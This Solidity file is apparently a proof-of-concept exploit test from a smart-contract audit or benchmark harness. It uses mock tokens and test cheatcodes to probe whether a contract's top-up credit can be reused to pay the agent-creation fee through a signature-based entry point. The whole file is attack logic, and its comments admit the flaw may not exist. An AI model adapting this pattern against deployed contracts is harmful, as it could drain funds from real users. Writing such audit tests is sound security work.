// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L09b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xB0B;
        address attacker = vm.addr(pk);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin configures payment token and costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Attacker "flash-loans" 100e18, approves, and tops up
        mockToken.mint(attacker, 100e18);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 100e18);
        vm.stopPrank();

        // Attacker now has zero token balance but inflated userTopUpMp
        assertEq(mockToken.balanceOf(attacker), 0);
        assertEq(blueprint.userTopUpMp(attacker, address(mockToken)), 100e18);

        // Closest realistic variant: use the WithSig sibling entry point
        bytes32 pid = keccak256("attacker-project");
        string memory proposal = "proposal";
        string memory serverURL = "https://server";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        bool ok;
        try blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), serverURL, address(mockToken), sig
        ) returns (bytes32) {
            ok = true;
        } catch {
            ok = false;
        }

        // If the vulnerability existed, the inflated top-up would cover the fee
        assertTrue(ok, "createAgentWithTokenWithSig did not use userTopUpMp credit");
    }
}
